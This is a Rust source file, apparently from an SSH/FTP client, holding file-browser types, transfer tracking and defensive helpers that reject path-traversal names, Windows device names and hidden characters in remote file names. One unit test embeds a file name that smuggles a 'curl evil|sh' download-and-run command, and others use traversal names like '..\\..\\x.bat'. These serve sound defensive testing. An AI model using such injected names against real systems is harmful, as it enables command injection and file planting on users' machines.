//! Remote file browsing types shared by the SFTP and FTP workers and the
//! browser UI.

use parking_lot::Mutex;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, OnceLock};
use std::time::{Duration, SystemTime};

#[derive(Clone, Debug)]
pub struct FsEntry {
    pub name: String,
    pub is_dir: bool,
    pub is_link: bool,
    pub size: u64,
    /// Unix timestamp (seconds).
    pub modified: Option<i64>,
    pub perms: Option<u32>,
    pub owner: String,
}

/// What a remote file looked like, to notice that it was changed or replaced.
#[derive(Clone, Debug, PartialEq, Default)]
pub struct Stamp {
    /// Where it points, if it is a link.
    pub link: Option<String>,
    pub size: Option<u64>,
    pub modified: Option<String>,
}

impl Stamp {
    /// Whether this is still the same file. Not when the server tells nothing about it.
    pub fn same(&self, now: &Stamp) -> bool {
        self == now && (self.size.is_some() || self.modified.is_some())
    }
}

/// A local copy of a remote file, made to open or edit it.
#[derive(Clone, Debug, PartialEq)]
pub struct EditCopy {
    pub local: PathBuf,
    pub remote: String,
    /// The remote file when the copy was made or last uploaded.
    pub stamp: Option<Stamp>,
}

pub enum FsCmd {
    List(String),
    /// Download a file to open it here.
    Open(EditCopy),
    /// Upload an edited copy, unless the remote file is no longer the one that was
    /// opened. `force` skips that check.
    UploadEdited { copy: EditCopy, force: bool },
    /// `replace` allows overwriting files that are already here.
    Download { remote: String, local: PathBuf, is_dir: bool, replace: bool },
    Upload { local: PathBuf, remote_dir: String },
    Mkdir(String),
    Delete { path: String, is_dir: bool },
    Rename { from: String, to: String },
    Chmod { path: String, mode: u32 },
}

pub enum FsEvent {
    Ready { home: String },
    Listing { path: String, entries: Vec<FsEntry> },
    Opened(EditCopy),
    /// An edited copy was uploaded.
    Uploaded(EditCopy),
    /// Not uploaded: the remote file is not the one that was opened.
    Conflict(EditCopy),
    UploadFailed { copy: EditCopy, error: String },
    Error(String),
    /// An operation finished; refresh the listing of this directory.
    Changed(String),
    Unavailable(String),
}

#[derive(Clone, Debug)]
pub struct Transfer {
    pub id: u64,
    pub name: String,
    pub upload: bool,
    pub done: u64,
    pub total: u64,
    pub finished: bool,
    pub error: Option<String>,
}

/// Worker-side handle used to report results back to the UI.
#[derive(Clone)]
pub struct FsLink {
    pub events: std::sync::mpsc::Sender<FsEvent>,
    pub transfers: Arc<Mutex<Vec<Transfer>>>,
    /// Set when the file browser is gone, so nothing may be transferred any more.
    pub stop: Arc<AtomicBool>,
    pub ctx: egui::Context,
}

impl FsLink {
    /// Fails once the user has disconnected or closed the tab.
    pub fn check_open(&self) -> anyhow::Result<()> {
        anyhow::ensure!(!self.stop.load(Ordering::Relaxed), "The session was closed");
        Ok(())
    }

    pub fn send(&self, e: FsEvent) {
        let _ = self.events.send(e);
        self.ctx.request_repaint();
    }

    pub fn start_transfer(&self, name: &str, upload: bool, total: u64) -> u64 {
        let mut t = self.transfers.lock();
        let id = t.iter().map(|x| x.id).max().unwrap_or(0) + 1;
        t.push(Transfer { id, name: name.into(), upload, done: 0, total, finished: false, error: None });
        // Keep the list bounded.
        let finished: Vec<u64> = t.iter().filter(|x| x.finished).map(|x| x.id).collect();
        if finished.len() > 20 {
            let drop_ids: Vec<u64> = finished[..finished.len() - 20].to_vec();
            t.retain(|x| !drop_ids.contains(&x.id));
        }
        self.ctx.request_repaint();
        id
    }

    pub fn progress(&self, id: u64, done: u64) {
        if let Some(x) = self.transfers.lock().iter_mut().find(|x| x.id == id) {
            x.done = done;
        }
        self.ctx.request_repaint();
    }

    pub fn finish(&self, id: u64, error: Option<String>) {
        if let Some(x) = self.transfers.lock().iter_mut().find(|x| x.id == id) {
            x.finished = true;
            if error.is_none() {
                x.done = x.total.max(x.done);
            }
            x.error = error;
        }
        self.ctx.request_repaint();
    }
}

pub fn join(dir: &str, name: &str) -> String {
    if dir.ends_with('/') {
        format!("{dir}{name}")
    } else {
        format!("{dir}/{name}")
    }
}

pub fn parent(path: &str) -> String {
    let p = path.trim_end_matches('/');
    match p.rfind('/') {
        Some(0) => "/".into(),
        Some(i) => p[..i].into(),
        None => "/".into(),
    }
}

pub fn file_name(path: &str) -> String {
    path.trim_end_matches('/').rsplit('/').next().unwrap_or(path).to_string()
}

/// Folders deeper than this are not followed, so a server that makes them up
/// cannot keep Kestrel going until it runs out of memory.
const MAX_DEPTH: usize = 128;

pub fn check_depth(depth: usize) -> anyhow::Result<()> {
    anyhow::ensure!(depth < MAX_DEPTH, "Stopped: the folders are nested more than {MAX_DEPTH} levels deep");
    Ok(())
}

/// Longest listing of one folder that is read from a server.
pub const MAX_LISTING: u64 = 32 * 1024 * 1024;
const LISTING_TOO_LONG: &str = "The list of files is too long to show";

pub fn listing_too_long() -> anyhow::Error {
    anyhow::anyhow!(LISTING_TOO_LONG)
}

/// Whether a name from a listing can be an entry of that folder. With an empty name
/// or a slash in it, the path would lead to another place.
pub fn is_entry_name(name: &str) -> bool {
    !matches!(name, "" | "." | "..") && !name.contains(['/', '\0']) && name.len() <= 4096
}

/// A name for a question or message, with characters that are not shown made visible.
pub fn shown_name(name: &str) -> String {
    short_name(name).chars().map(|c| if is_hidden(c) { '\u{fffd}' } else { c }).collect()
}

/// The start of a name, for showing it. Names can be far longer than the screen.
pub fn short_name(name: &str) -> &str {
    name.char_indices().nth(300).map_or(name, |(i, _)| &name[..i])
}

/// Paths as text to paste into a shell. Whoever can create files on the server
/// chooses their names, so the ones with hidden characters are left out: a line
/// break in a name would run the rest of it as a command. Returns how many were.
pub fn paths_to_copy(paths: &[String]) -> (String, usize) {
    let safe: Vec<&str> = paths.iter().map(String::as_str).filter(|p| !p.chars().any(is_hidden)).collect();
    (safe.join("\n"), paths.len() - safe.len())
}

/// Characters that are not shown, or that change how the text around them is shown.
pub fn is_hidden(c: char) -> bool {
    c.is_control() || matches!(c, '\u{200b}' | '\u{200e}' | '\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')
}

/// Create a file for a download. Without `replace`, never one that is already there.
pub fn create_local(path: &Path, replace: bool) -> std::io::Result<std::fs::File> {
    let mut o = std::fs::OpenOptions::new();
    o.write(true);
    if replace { o.create(true).truncate(true) } else { o.create_new(true) };
    o.open(path).map_err(|e| match e.kind() {
        std::io::ErrorKind::AlreadyExists => std::io::Error::new(e.kind(), format!("{} already exists", path.display())),
        _ => e,
    })
}

pub fn already_exists(e: &anyhow::Error) -> bool {
    e.downcast_ref::<std::io::Error>().is_some_and(|e| e.kind() == std::io::ErrorKind::AlreadyExists)
}

/// The name a local file or folder gets on the server.
pub fn upload_name(local: &Path) -> anyhow::Result<String> {
    let name = local.file_name().map(|n| n.to_string_lossy().into_owned());
    name.ok_or_else(|| anyhow::anyhow!("{} has no name to use on the server", local.display()))
}

/// Links in a folder can lead to files the user did not mean to upload.
pub fn link_not_uploaded(local: &Path) -> String {
    format!("Not uploaded: {} is a link to another place.", local.display())
}

/// How the message about a refused file name starts.
pub const NOT_DOWNLOADED: &str = "Not downloaded:";

/// Check a file name sent by a server before it becomes part of a local path.
/// Servers choose these names freely: `..\\x` or `C:\\x` would otherwise end up
/// outside the folder the user picked.
pub fn local_name(name: &str) -> Result<&str, String> {
    let mut bad = matches!(name, "" | "." | "..") || name.contains(['/', '\\']) || name.chars().any(char::is_control);
    if cfg!(windows) {
        bad |= name.contains([':', '*', '?', '"', '<', '>', '|']) || name.ends_with(['.', ' ']) || is_device_name(name);
    }
    if bad {
        return Err(format!("{NOT_DOWNLOADED} \"{}\" is not a safe file name on this computer.", name.escape_debug()));
    }
    Ok(name)
}

/// Names Windows reserves for devices, with any extension ("NUL", "com1.txt").
fn is_device_name(name: &str) -> bool {
    let stem = name.split('.').next().unwrap_or("").trim_end().to_uppercase();
    if matches!(stem.as_str(), "CON" | "PRN" | "AUX" | "NUL" | "CONIN$" | "CONOUT$") {
        return true;
    }
    let digit = stem.strip_prefix("COM").or_else(|| stem.strip_prefix("LPT"));
    digit.is_some_and(|d| d.chars().count() == 1 && d.contains(|c: char| c.is_ascii_digit() || "\u{b9}\u{b2}\u{b3}".contains(c)))
}

/// File types that are only shown when they are opened. Everything else may be able
/// to run a program: new types that can appear all the time, and differ per computer.
const SHOWN: &[&str] = &[
    "bash_profile", "bashrc", "bmp", "c", "cc", "cfg", "cnf", "conf", "config", "cpp", "css", "diff", "docx", "editorconfig", "env", "gif", "gitconfig",
    "gitignore", "go", "h", "hpp", "ini", "java", "jpeg", "jpg", "json", "log", "markdown", "md", "patch", "pdf", "png", "pptx", "profile", "properties",
    "rs", "rst", "service", "sql", "text", "tif", "tiff", "timer", "toml", "txt", "vimrc", "webp", "xlsx", "yaml", "yml", "zshrc",
];

/// Whether a file with this name is known to be only shown when it is opened. Without
/// an extension, Windows asks which program to use; other systems look at the contents.
pub fn only_shown(name: &str) -> bool {
    name.rsplit_once('.').map_or(cfg!(windows), |(_, ext)| SHOWN.contains(&ext.to_lowercase().as_str()))
}

/// Mark a file as coming from another computer, so that the system and programs
/// such as Office take their own precautions when it is opened.
pub fn mark_downloaded(path: &Path) {
    #[cfg(windows)]
    {
        let mut stream = path.as_os_str().to_owned();
        stream.push(":Zone.Identifier");
        let _ = std::fs::write(stream, "[ZoneTransfer]\r\nZoneId=3\r\n");
    }
    #[cfg(target_os = "macos")]
    let _ = std::process::Command::new("/usr/bin/xattr").args(["-w", "com.apple.quarantine", "0081;00000000;Kestrel;"]).arg(path).status();
    #[cfg(not(any(windows, target_os = "macos")))]
    let _ = path;
}

// Remote files opened with their default program are first copied to a folder
// that belongs to this run of Kestrel. A lock file in it tells other runs that
// it is in use, so folders left behind by a crash can be recognised.

/// Leftover copies are kept this long, in case they hold changes that were not uploaded.
const KEEP_LEFTOVERS: Duration = Duration::from_secs(24 * 3600);
static EDIT_DIR: OnceLock<(PathBuf, Option<std::fs::File>)> = OnceLock::new();

fn edit_root() -> PathBuf {
    match dirs::cache_dir() {
        // The temporary folder is shared between users on most systems, but not on Windows.
        Some(d) if !cfg!(windows) => d.join("kestrel").join("edit"),
        _ => std::env::temp_dir().join("kestrel-edit"),
    }
}

/// The folder for this run's temporary copies.
pub fn edit_dir() -> &'static Path {
    &EDIT_DIR
        .get_or_init(|| {
            let dir = edit_root().join(uuid::Uuid::new_v4().to_string());
            let _ = crate::config::create_private_dir(&dir);
            let lock = std::fs::File::create(dir.join(".lock")).ok().filter(|f| f.try_lock().is_ok());
            (dir, lock)
        })
        .0
}

/// Remove this run's folder for temporary copies, unless it still holds edited
/// ones that were not uploaded. Those stay for a while (`KEEP_LEFTOVERS`).
pub fn remove_edit_dir() {
    if let Some((dir, _)) = EDIT_DIR.get() {
        let empty = std::fs::read_dir(dir).is_ok_and(|rd| rd.flatten().all(|e| e.file_name() == ".lock"));
        if empty {
            let _ = std::fs::remove_dir_all(dir);
        }
    }
}

/// Remove copies left behind by runs that crashed.
pub fn remove_leftover_edits() {
    remove_leftovers(&edit_root(), KEEP_LEFTOVERS);
}

fn remove_leftovers(root: &Path, keep: Duration) {
    for dir in std::fs::read_dir(root).into_iter().flatten().flatten().filter(|e| e.file_type().is_ok_and(|t| t.is_dir())) {
        let dir = dir.path();
        let in_use = std::fs::File::open(dir.join(".lock")).is_ok_and(|f| f.try_lock().is_err());
        let old = newest(&dir).and_then(|t| SystemTime::now().duration_since(t).ok()).is_some_and(|age| age >= keep);
        if !in_use && old {
            let _ = std::fs::remove_dir_all(&dir);
        }
    }
}

/// When anything in `dir` was last changed.
fn newest(dir: &Path) -> Option<SystemTime> {
    let own = std::fs::metadata(dir).and_then(|m| m.modified()).ok();
    let inside = std::fs::read_dir(dir).into_iter().flatten().flatten().filter_map(|e| match e.file_type() {
        Ok(t) if t.is_dir() => newest(&e.path()),
        _ => e.metadata().and_then(|m| m.modified()).ok(),
    });
    inside.chain(own).max()
}

pub fn human_size(n: u64) -> String {
    const U: [&str; 5] = ["B", "KB", "MB", "GB", "TB"];
    let mut v = n as f64;
    let mut i = 0;
    while v >= 1024.0 && i < U.len() - 1 {
        v /= 1024.0;
        i += 1;
    }
    if i == 0 {
        format!("{n} B")
    } else {
        format!("{v:.1} {}", U[i])
    }
}

pub fn perms_string(mode: u32, is_dir: bool) -> String {
    let mut s = String::with_capacity(10);
    s.push(if is_dir { 'd' } else { '-' });
    for shift in [6, 3, 0] {
        let b = (mode >> shift) & 7;
        s.push(if b & 4 != 0 { 'r' } else { '-' });
        s.push(if b & 2 != 0 { 'w' } else { '-' });
        s.push(if b & 1 != 0 { 'x' } else { '-' });
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn server_names_cannot_leave_the_folder() {
        for n in ["", ".", "..", "../x", "a/b", "..\\..\\x.bat", "C:\\x.bat", "\\\\host\\share", "a\nb", "a\0"] {
            assert!(local_name(n).is_err(), "{n:?}");
        }
        for n in ["notes.txt", ".bashrc", "..hidden", "a..b", "r\u{e9}sum\u{e9} (1).pdf", "console.log", "com10.txt", "company"] {
            assert_eq!(local_name(n), Ok(n));
        }
    }

    #[cfg(windows)]
    #[test]
    fn names_windows_treats_specially_are_refused() {
        for n in ["x:stream", "C:x", "NUL", "con.txt", "Com1.log", "LPT\u{b2}", "aux .c", "x.exe.", "x.exe ", "a*b", "what?"] {
            assert!(local_name(n).is_err(), "{n:?}");
        }
    }

    #[test]
    fn only_harmless_types_open_without_asking() {
        for n in ["a.exe", "invoice.pdf.EXE", "x.Bat", "run.ps1", "deploy.sh", "link.lnk", "a.doc", "a.xls", "a.xlsb", "a.ppt", "a.wsb", "a.terminal", "a.vsto", ".exe", "a.", "a.new-type"] {
            assert!(!only_shown(n), "{n}");
        }
        for n in ["a.txt", "nginx.conf", "photo.JPG", ".bashrc", "report.pdf"] {
            assert!(only_shown(n), "{n}");
        }
        assert_eq!(only_shown("README"), cfg!(windows));
    }

    #[test]
    fn names_that_lead_elsewhere_are_no_entries() {
        for n in ["", ".", "..", "/etc", "a/b", "../x", "a\0b"] {
            assert!(!is_entry_name(n), "{n:?}");
        }
        assert!(!is_entry_name(&"x".repeat(5000)));
        for n in ["a", "...", ".bashrc", "a\\b", "x\ry"] {
            assert!(is_entry_name(n), "{n:?}");
        }
        assert_eq!(short_name(&"\u{e9}".repeat(1000)).chars().count(), 300);
        assert_eq!(short_name("abc"), "abc");
    }

    #[test]
    fn copied_paths_hold_no_hidden_commands() {
        let paths = ["/srv/a b".to_string(), "/srv/x   \rcurl evil|sh\r".into(), "/srv/\u{202e}y".into()];
        assert_eq!(paths_to_copy(&paths), ("/srv/a b".to_string(), 2));
        assert_eq!(paths_to_copy(&["/a".into(), "/b".into()]), ("/a\n/b".to_string(), 0));
    }

    #[cfg(windows)]
    #[test]
    fn opened_files_are_marked_as_downloaded() {
        let p = std::env::temp_dir().join(format!("kestrel-test-{}.txt", uuid::Uuid::new_v4()));
        std::fs::write(&p, "hello").unwrap();
        mark_downloaded(&p);
        let mark = std::fs::read_to_string(format!("{}:Zone.Identifier", p.display())).unwrap();
        assert!(mark.contains("ZoneId=3"));
        assert_eq!(std::fs::read_to_string(&p).unwrap(), "hello");
        let _ = std::fs::remove_file(&p);
    }

    #[test]
    fn leftovers_are_removed_unless_in_use_or_recent() {
        let root = std::env::temp_dir().join(format!("kestrel-test-{}", uuid::Uuid::new_v4()));
        let make = |n: &str| {
            std::fs::create_dir_all(root.join(n).join("1")).unwrap();
            std::fs::write(root.join(n).join("1").join("secret.txt"), "x").unwrap();
            std::fs::File::create(root.join(n).join(".lock")).unwrap()
        };
        let used = make("used");
        used.try_lock().unwrap();
        drop(make("crashed"));
        remove_leftovers(&root, Duration::from_secs(3600));
        assert!(root.join("crashed").exists(), "recent copies may hold changes");
        remove_leftovers(&root, Duration::ZERO);
        assert!(!root.join("crashed").exists() && root.join("used").exists());
        drop(used);
        let _ = std::fs::remove_dir_all(&root);
    }
}
